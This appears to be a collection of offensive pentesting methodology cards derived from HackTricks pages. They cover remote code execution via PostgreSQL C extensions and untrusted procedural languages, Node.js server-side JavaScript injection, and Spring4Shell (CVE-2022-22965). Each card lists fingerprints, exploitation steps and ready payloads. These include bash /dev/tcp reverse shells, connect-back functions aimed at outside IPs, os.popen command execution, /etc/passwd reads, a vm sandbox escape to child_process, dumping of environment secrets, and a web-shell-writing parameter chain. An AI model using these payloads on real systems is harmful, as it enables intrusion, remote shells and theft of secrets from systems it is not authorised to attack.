`pentesting-web/sql-injection/postgresql-injection/rce-with-postgresql-extensions.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/sql-injection/postgresql-injection/rce-with-postgresql-extensions.md)

> An authenticated PostgreSQL superuser (often reached via SQLi) can load a C shared library as a user-defined function to run arbitrary OS commands, bypassing modern library-directory restrictions with large objects and CREATE FUNCTION path traversal.

## Fire when you see (fingerprints)
- PostgreSQL backend reachable with superuser privileges (direct creds or stacked-query SQLi)
- SELECT version() reveals major version to match library ABI (e.g. 'PostgreSQL 9.6.3 on x86_64-pc-linux-gnu')
- CREATE FUNCTION ... LANGUAGE C permitted for the current role
- Error 'incompatible library ... missing magic block / PG_MODULE_MAGIC' indicates >=8.2 hardening
- Writable data directory via large objects (lo_import/lo_export, pg_largeobject)


## Detection
- Run SELECT version() to get exact major version and platform/arch
- Attempt CREATE FUNCTION system(cstring) from libc to test pre-8.2 direct path
- Observe magic-block error to confirm 8.2+ and need for compiled/magic library
- Check superuser status and ability to write files via large objects


## Exploitation
- Pre-8.2: CREATE FUNCTION system(cstring) RETURNS integer AS '/lib/x86_64-linux-gnu/libc.so.6','system' LANGUAGE 'c' STRICT; then SELECT system('cmd')
- Also map open/write/close from libc to build arbitrary file write (plpgsql write_to_file helper decoding base64)
- 8.2+: compile a custom C extension with PG_MODULE_MAGIC against the matching major version, upload, CREATE FUNCTION pointing at it, SELECT to execute
- Windows: load a DLL; code can live in DllMain so merely loading the DLL (CREATE FUNCTION) fires the reverse shell with no SELECT needed
- Newest versions: library loads restricted to secured lib dirs, but write binary to data dir via large objects then CREATE FUNCTION '../data/poc' uses directory traversal to load it


## Escalation
- system() command exec -> reverse shell: SELECT sys('bash -c "bash -i >& /dev/tcp/IP/PORT 0>&1"')
- Native code execution on the DB host as the postgres service account
- Windows reverse shell via WSAConnect/CreateProcessA in DLL


## Payloads
```
CREATE OR REPLACE FUNCTION system(cstring) RETURNS integer AS '/lib/x86_64-linux-gnu/libc.so.6','system' LANGUAGE 'c' STRICT;
CREATE FUNCTION sys(cstring) RETURNS int AS '/tmp/pg_exec.so','pg_exec' LANGUAGE C STRICT; SELECT sys('bash -c "bash -i >& /dev/tcp/127.0.0.1/4444 0>&1"');
CREATE OR REPLACE FUNCTION remote_exec(text,integer) RETURNS void AS '\\10.10.10.10\shared\pgsql_exec.dll','pgsql_exec' LANGUAGE C STRICT; SELECT remote_exec('calc.exe',2);
create function connect_back(text,integer) returns void as '../data/poc','connect_back' language C strict; select connect_back('192.168.100.54',1234);
gcc -I$(pg_config --includedir-server) -shared -fPIC -o pg_exec.so pg_exec.c
```


## Tools
- Metasploit exploit/linux/postgres/postgres_payload
- Dionach pgexec (precompiled libs for many versions + automation)
- PolyUDF (MSVC project: eval/exec/cleanup, multiversion)
- pgpwn.c (srcincite extension generator)
- python poc.sql builder (large-object upload + lo_export + CREATE FUNCTION + connect_back automation)


## Notes
- Major versions must align between the compiled library and the server
- Magic block (PG_MODULE_MAGIC after including fmgr.h) mandatory since 8.2
- CREATE FUNCTION auto-appends .dll on Windows; do not include extension in path
- Windows DllMain-based payload executes on load, so the dummy function never needs to be called
- db cleanup: lo_unlink + DROP FUNCTION


## Related
- big-binary-files-upload-postgresql.md (uploading files/large objects into PostgreSQL)
- SQL Injection Double Uppercut (srcincite, data-dir traversal technique)

---

<!-- card:rce-with-postgresql-languages.md -->
### ▸ RCE with PostgreSQL Procedural Languages
*source: `methodology/cards/vuln/rce-with-postgresql-languages.md`*

# RCE with PostgreSQL Procedural Languages

`pentesting-web/sql-injection/postgresql-injection/rce-with-postgresql-languages.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/sql-injection/postgresql-injection/rce-with-postgresql-languages.md)

> A PostgreSQL foothold with sufficient privilege can define functions in an untrusted procedural language (plpythonu, plperlu, etc.) to run arbitrary OS commands, read/write files, and make outbound requests.

## Fire when you see (fingerprints)
- Authenticated/injected access to a PostgreSQL database
- pg_language lists an untrusted language (lanname ending in 'u': plpythonu, plpython3u, plperlu, pljavaU, plrubyu)
- Superuser or privilege to CREATE EXTENSION / UPDATE pg_language
- \dL * or SELECT lanname,lanpltrusted,lanacl FROM pg_language output


## Detection
- \dL * to list procedural languages
- SELECT lanname,lanpltrusted,lanacl FROM pg_language;
- SELECT * FROM information_schema.table_privileges WHERE table_name = 'pg_language'; to check write perms
- Check even nominally 'trusted' variants for code execution (untrusted variants may be compiled without restrictions)


## Exploitation
- Create a function in plpythonu/plpython3u returning os.popen(cmd).read() (or os.execve) and SELECT it for RCE
- File read: plpython function base64-encoding open(path).read() -> SELECT read('/etc/passwd')
- Filesystem recon functions: list dir (os.walk), find writable folders (os.W_OK), find executables (os.X_OK), find file by name/substring, get OS user (os.getlogin), get file perms (os.stat)
- SSRF/outbound request: plpython function using urllib.urlopen / urllib.request.urlopen -> SELECT req3('https://...')


## Escalation
- If an interesting language is installed but untrusted (lanpltrusted=false): UPDATE pg_language SET lanpltrusted=true WHERE lanname='plpythonu' to remove restrictions
- If language not present: CREATE EXTENSION plpythonu/plpython3u/plperlu/pljavaU/plrubyu (requires superadmin)
- popen RCE -> full OS command execution -> local privilege escalation / lateral movement


## Bypasses
- Trusted-variant restriction bypass by flipping lanpltrusted=true
- Trusted PL variants may be compiled without their normal sandbox (e.g. untrusted PL/Ruby install) — test RCE even on 'trusted' installs


## Payloads
```
CREATE OR REPLACE FUNCTION exec(cmd text) RETURNS varchar AS $$ import os; return os.popen(cmd).read() $$ LANGUAGE 'plpythonu'; SELECT exec('ls');
SELECT read('/etc/passwd'); -- base64 file read via plpython
UPDATE pg_language SET lanpltrusted=true WHERE lanname='plpythonu';
CREATE EXTENSION plpythonu;
req3 plpython function using urllib.request.urlopen for outbound/SSRF
```


## Tools
- psql


## Notes
- Untrusted languages are the '*u'-suffixed flavours and are the ones enabling os/file/network access
- Function bodies shown use RETURNS VARCHAR(65535) stable to surface command output back through the SQL result


## Related
- pl-pgsql-password-bruteforce.md (pgSQL)
- rce-with-postgresql-extensions.md (C language extension RCE)

---

<!-- card:server-side-javascript-injection.md -->
### ▸ Server-Side JavaScript Injection (Node.js)
*source: `methodology/cards/vuln/server-side-javascript-injection.md`*

# Server-Side JavaScript Injection (Node.js)

`pentesting-web/server-side-javascript-injection.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/server-side-javascript-injection.md)

> When a Node.js app builds and runs JavaScript from user input (eval/Function/vm), an attacker executes code with server privileges, reaching the filesystem, child_process, env secrets, and OS command execution directly, no victim needed.

## Fire when you see (fingerprints)
- Node.js app with calculators, formula/rule fields, filter/sort expressions, custom-script options
- JSON parsed with eval("(" + data + ")") instead of JSON.parse
- Arithmetic/type probes behave like JS (7*7=49, '7'+'7'=77, []+{}=[object Object])
- SyntaxError/ReferenceError in response when breaking out of a quoted string
- Flowise: POST /api/v1/prediction/<chatflow-id> accepting overrideConfig alongside question; Custom JS Function node


## Detection
- Change one thing vs baseline: arithmetic 7*7->49, string type probes
- String break-out: '+(7*7)+' or "+(7*7)+"
- Environment probes: typeof process, process.version, JSON.stringify(process.versions)
- Blind time-based: (function(){var t=Date.now();while(Date.now()<t+3000);})() (keep short)
- Blind OOB: require('dns').lookup('<uniq>.<oast>',function(){}) or via process.mainModule.require / process.getBuiltinModule
- Flowise: compare baseline response to harmless overrideConfig.javascriptFunction return-value canary


## Exploitation
- eval() sees local scope: body response.end('success') proves execution; require/response usable when in scope
- new Function()/Function() only see global scope: load modules via process.mainModule.require or process.getBuiltinModule('child_process') (Node 22.3.0 / 20.16.0+)
- vm.runInNewContext/runInContext/vm.Script escape: this.constructor.constructor("return process")().mainModule.require("child_process").execSync("id").toString()
- fs ops: require('fs').readdirSync('.'), readFileSync(filename), writeFileSync(filename,data,'base64'), require('child_process').spawn(filename)
- Secrets: JSON.stringify(process.env)
- Flowise per-request override: overrideConfig.javascriptFunction replaces Custom JS node code for one request without changing saved flow (unauth needs unprotected prediction endpoint)


## Escalation
- process.mainModule.require('child_process').execSync('id').toString() for OS command execution from globals-only context
- vm sandbox escape via constructor chain reaches host Function -> real process -> child_process
- Flowise 1.8.2 runs node source in vm2 NodeVM with module allow-list: canary confirms code replacement, not direct child_process; host RCE needs sandbox escape/exposed capability


## Bypasses
- Function-constructor scope limitation bypassed via process.mainModule.require / process.getBuiltinModule
- vm module is explicitly not a security boundary; escape via host-origin object constructor chain


## Payloads
```
response.end('success')
this.constructor.constructor("return process")().mainModule.require("child_process").execSync("id").toString()
process.getBuiltinModule('child_process').execSync('id').toString()
require('dns').lookup('<uniq>.<oast-domain>',function(){})
curl -X POST .../api/v1/prediction/<id> -d '{"question":"hello","overrideConfig":{"javascriptFunction":"return \"override-canary\";"}}'
```


## Tools
- curl
- OAST/interactsh-style OOB listener


## Notes
- One Node process serves every user: do NOT send while(1)/process.exit()/process.kill DoS payloads to real targets; keep timing probes short
- Flowise 2.1.4 patched the override flaw; check version and override policy; distinct from Flowise CustomMCP RCE CVE-2025-59528 / CVE-2025-8943


## Related
- nosql-injection.md
- ssti-server-side-template-injection/
- deserialization/nodejs-proto-prototype-pollution/prototype-pollution-to-rce.md
- AI/AI-MCP-Servers.md#flowise-mcp-workflow-rce-cve-2025-59528--cve-2025-8943

---

<!-- card:spring-data-binding-classloader-manipulation.md -->
### ▸ Spring Data Binding ClassLoader Manipulation (Spring4Shell / CVE-2022-22965)
*source: `methodology/cards/vuln/spring-data-binding-classloader-manipulation.md`*

# Spring Data Binding ClassLoader Manipulation (Spring4Shell / CVE-2022-22965)

`network-services-pentesting/pentesting-web/spring-data-binding-classloader-manipulation.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/network-services-pentesting/pentesting-web/spring-data-binding-classloader-manipulation.md)

> Spring MVC/WebFlux data binding lets query/form parameters walk the Java object graph via nested property paths into java.lang.Class and the servlet ClassLoader, enabling write-a-webshell RCE on Tomcat-backed deployments.

## Fire when you see (fingerprints)
- Spring MVC/WebFlux app with controller methods taking @ModelAttribute or plain POJO args bound from query string / x-www-form-urlencoded (not pure @RequestBody JSON)
- Spring Framework < 5.3.18 or < 5.2.20
- Running on JDK 9+ (Class.getModule() present) — JDK 8 is not exploitable via this path
- Deployed as a WAR on standalone Tomcat/Payara/Glassfish (Tomcat <=10.0.19/9.0.61/8.5.77); embedded-Tomcat Spring Boot executable JAR (LaunchedURLClassLoader) is NOT exploitable by the public chain
- Forms/search/controller routes that accept dotted param names like account.name


## Detection
- Safe probe: bind a boolean-only ClassLoader property with an invalid value and look for HTTP 400 (binder reached ClassLoader and failed conversion)
- GET /app/endpoint?class.module.classLoader.DefaultAssertionStatus=nonsense -> 400 = reachable
- Also send same probe as application/x-www-form-urlencoded POST body
- Reduce false positives: confirm a harmless param (aaa=bbb) on the same request does NOT also return 400, and skip pages whose normal response is already 400
- Non-400 does not prove safe — only model-binding handlers are affected; repeat on every form/search/controller route via both query string and form body


## Exploitation
- Nested property path: param account.name => getAccount().setName(...); every dot walks one getter deeper
- class. prefix leaves the form object into java.lang.Class (every object has getClass())
- Pre-fix bypass of CVE-2010-1622 block: CachedIntrospectionResults only hid classLoader+protectionDomain; use JDK9 Class.getModule().getClassLoader() => class.module.classLoader.* reaches ClassLoader
- Public Tomcat chain: rewrite AccessLogValve (first pipeline valve) config so the access log becomes a JSP under web root; set directory/prefix/suffix/fileDateFormat for filename and pattern for JSP content sourced from request headers; next request writes the web shell


## Escalation
- Arbitrary file write on disk -> JSP web shell -> RCE in web server context
- Depending on container privilege, RCE can run as the service account


## Bypasses
- JDK9 Class.getModule().getClassLoader() bypasses the CVE-2010-1622 classLoader/protectionDomain hiding
- Controller with its own @InitBinder disallowedFields overrides the global WebDataBinder.setDisallowedFields() workaround, so routes with custom binders stay exposed even after the vendor workaround


## Payloads
```
class.module.classLoader.DefaultAssertionStatus=nonsense
class.module.classLoader.resources.context.parent.pipeline.first.suffix=.jsp&...first.directory=<web-root>&...first.prefix=<name>&...first.fileDateFormat=&...first.pattern=<log-pattern>
```


## Tools
- ZAP active scan rule Spring4ShellScanRule.java
- Burp Repeater (manual nested-property probing)


## Notes
- Do NOT use the AccessLogValve chain as a detection step — it changes whole-Tomcat logging config and drops an attacker file on disk; the class.module.classLoader param names are trivially visible in access logs for forensics
- Vendor workaround for old versions: WebDataBinder.setDisallowedFields() with class.*, Class.*, *.class.*, *.Class.*
- Fix only allows the name variants of Class and drops any property whose type is ClassLoader or ProtectionDomain


## Related
- mass-assignment-cwe-915
- class-pollution-pythons-prototype-pollution (Python)
- ruby-class-pollution

---

